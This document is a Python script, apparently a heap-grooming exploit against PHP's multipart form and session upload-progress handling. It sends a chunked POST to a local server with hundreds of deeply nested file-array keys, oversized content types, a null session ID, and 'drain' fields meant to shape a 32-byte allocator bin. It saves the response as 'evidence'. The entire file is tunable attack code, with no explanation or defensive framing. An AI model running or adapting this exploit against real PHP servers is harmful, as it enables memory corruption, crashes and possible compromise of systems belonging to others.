import argparse
import socket
import sys
import time


HOST = "127.0.0.1"
PORT = 8080
BND = b"C" * 10


def part(name: bytes, value: bytes = b"", filename=None, ctype=None) -> bytes:
    out = b"--" + BND + b'\r\nContent-Disposition: form-data; name="' + name + b'"'
    if filename is not None:
        out += b'; filename="' + filename + b'"'
    out += b"\r\n"
    if ctype is not None:
        out += b"Content-Type: " + ctype + b"\r\n"
    return out + b"\r\n" + value + b"\r\n"


def build(args) -> bytes:
    out = bytearray()
    out += part(b"PHPSESSID", b"\x00")
    for i in range(args.early_f5):
        out += part(("g%04d" % i).encode(), b"G" * args.early_f5_len)
    for i in range(args.early_d9):
        out += part(("e%04d" % i).encode(), b"E" * args.early_d9_len)
    for i in range(args.parts):
        ctype = b"C" * 103 if i == 0 else (b"C" * 231 if i == 1 else b"application/octet-stream")
        fn = b"A" if i < 2 else b""
        name = ("files[R%05d%s]" % (i, "K" * args.key_pad)).encode() + b"[a]" * (args.depth - 2)
        out += part(name, filename=fn, ctype=ctype)
    for i in range(args.fillers):
        out += part(("f%04d" % i).encode().ljust(103, b"x")[:103], b"v" * 8)
    if args.reorder:
        for i in range(args.burners):
            out += part(("u%02d" % i).encode(), b"U" * args.burner_len)
        for i in range(args.fs10):
            out += part(("z%04d" % i).encode(), b"Z" * args.fs10_len)
    for i in range(args.fs9):
        out += part(("w%04d" % i).encode(), b"W" * args.fs9_len)
    for i in range(args.d9):
        out += part(("v%04d" % i).encode(), b"V" * args.d9_len)
    for i in range(args.big):
        out += part(("b%04d" % i).encode(), b"B" * args.big_len)
    for i in range(args.big2):
        out += part(("c%04d" % i).encode(), b"C" * args.big2_len)
    if not args.reorder:
        for i in range(args.burners):
            out += part(("u%02d" % i).encode(), b"U" * args.burner_len)
        for i in range(args.fs10):
            out += part(("z%04d" % i).encode(), b"Z" * args.fs10_len)
        for i in range(args.fs9):
            out += part(("w%04d" % i).encode(), b"W" * args.fs9_len)
        for i in range(args.d9):
            out += part(("v%04d" % i).encode(), b"V" * args.d9_len)
    for i in range(getattr(args, "d6", 0)):
        out += part(("D6%02d" % i).encode(), b"6" * getattr(args, "d6_len", 30))
    for i in range(getattr(args, "d10", 0)):
        out += part(("DA%02d" % i).encode(), b"A" * getattr(args, "d10_len", 78))
    out += part(b"PHP_SESSION_UPLOAD_PROGRESS", b"k" * args.progress_len)
    for i in range(getattr(args, "drain", 0)):
        out += part(("Q%02d" % i).encode(), b"Q" * getattr(args, "drain_len", 7))
    if getattr(args, "file_after_drain", False):
        out += part(b"f", b"X", filename=b"f.txt", ctype=b"application/octet-stream")
    for i in range(args.tail):
        tlen = getattr(args, "tail_long_len", 8000) if i < getattr(args, "tail_long", 0) else args.tail_len
        out += part(("t%02d" % i).encode(), b"T" * tlen)
    out += b"--" + BND + b"--\r\n"
    return bytes(out)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--parts", type=int, default=860)
    ap.add_argument("--depth", type=int, default=64)
    ap.add_argument("--key-pad", type=int, default=90)
    ap.add_argument("--fillers", type=int, default=14)
    ap.add_argument("--big", type=int, default=78)
    ap.add_argument("--big-len", type=int, default=8000)
    ap.add_argument("--big2", type=int, default=0)
    ap.add_argument("--big2-len", type=int, default=100000)
    ap.add_argument("--burners", type=int, default=20)
    ap.add_argument("--burner-len", type=int, default=4000)
    ap.add_argument("--fs10", type=int, default=0)
    ap.add_argument("--fs10-len", type=int, default=90)
    ap.add_argument("--fs9", type=int, default=0)
    ap.add_argument("--fs9-len", type=int, default=79)
    ap.add_argument("--d9", type=int, default=0)
    ap.add_argument("--d9-len", type=int, default=65)
    ap.add_argument("--early-d9", type=int, default=0)
    ap.add_argument("--early-d9-len", type=int, default=65)
    ap.add_argument("--early-f5", type=int, default=0)
    ap.add_argument("--early-f5-len", type=int, default=30)
    ap.add_argument("--progress-len", type=int, default=4000)
    ap.add_argument("--d6", type=int, default=0)
    ap.add_argument("--d6-len", type=int, default=30)
    ap.add_argument("--d10", type=int, default=0)
    ap.add_argument("--d10-len", type=int, default=78)
    ap.add_argument("--tail", type=int, default=0)
    ap.add_argument("--tail-len", type=int, default=35)
    ap.add_argument("--drain", type=int, default=0,
                    help="small form fields after the progress field to empty the 32B bin")
    ap.add_argument("--drain-len", type=int, default=7)
    ap.add_argument("--file-after-drain", action="store_true",
                    help="send a file field after the drain fields (triggers FILE_START session init)")
    ap.add_argument("--reorder", action="store_true")
    ap.add_argument("--chunked", action="store_true", default=True)
    ap.add_argument("--content-length", action="store_true")
    ap.add_argument("--out", default="evidence/local_a1_tune.raw")
    ap.add_argument("--path", default="/test.php?q0000000=v&q0000001=v&q0000002=v&q0000003=v&q0000004=v")
    args = ap.parse_args()
    body = build(args)
    print("BODY", len(body), "parts", args.parts, "depth", args.depth, "big", args.big, "blen", args.big_len, flush=True)
    hdr = (
        f"POST {args.path} HTTP/1.1\r\nHost: {HOST}:{PORT}\r\n"
        f"Content-Type: multipart/form-data; boundary={BND.decode()}\r\n"
        + (f"Content-Length: {len(body)}\r\n" if args.content_length else "Transfer-Encoding: chunked\r\n")
        + "Connection: close\r\n\r\n"
    ).encode()
    s = socket.create_connection((HOST, PORT), timeout=180)
    s.settimeout(180)
    raw = bytearray()
    try:
        s.sendall(hdr)
        if args.content_length:
            s.sendall(body)
        else:
            for i in range(0, len(body), 65536):
                q = body[i:i + 65536]
                s.sendall(("%x\r\n" % len(q)).encode() + q + b"\r\n")
            s.sendall(b"0\r\n\r\n")
        while True:
            c = s.recv(65536)
            if not c:
                break
            raw += c
    except Exception as exc:
        print("RECVERR", repr(exc), flush=True)
    finally:
        s.close()
    open(args.out, "wb").write(raw)
    print("RESP", len(raw), bytes(raw[:300]), flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
